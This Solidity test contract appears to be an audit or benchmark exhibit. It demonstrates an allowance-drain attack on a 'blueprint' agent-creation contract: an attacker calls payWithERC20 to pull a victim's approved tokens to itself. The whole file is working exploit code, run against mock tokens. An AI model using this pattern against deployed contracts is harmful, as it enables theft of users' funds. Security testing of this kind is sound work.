// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant CREATE_COST = 100e18;
    uint256 private constant VICTIM_FUNDS = 1000e18;
    uint256 private constant DRAIN_AMOUNT = 900e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, VICTIM_FUNDS);
        vm.prank(victim);
        mockToken.approve(address(blueprint), VICTIM_FUNDS);
    }

    function _submitSigPath(address attacker, address victim, bytes32 pid) private {
        string memory proposal = "base64-proposal";
        string memory serverURL = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid,
            proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig
        );
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xB0B);

        _setupPayment();
        _fundVictim(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_admin_action", 1);

        bytes32 pid = keccak256("sig-path-drain-project");
        _submitSigPath(attacker, victim, pid);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), DRAIN_AMOUNT, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), DRAIN_AMOUNT, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
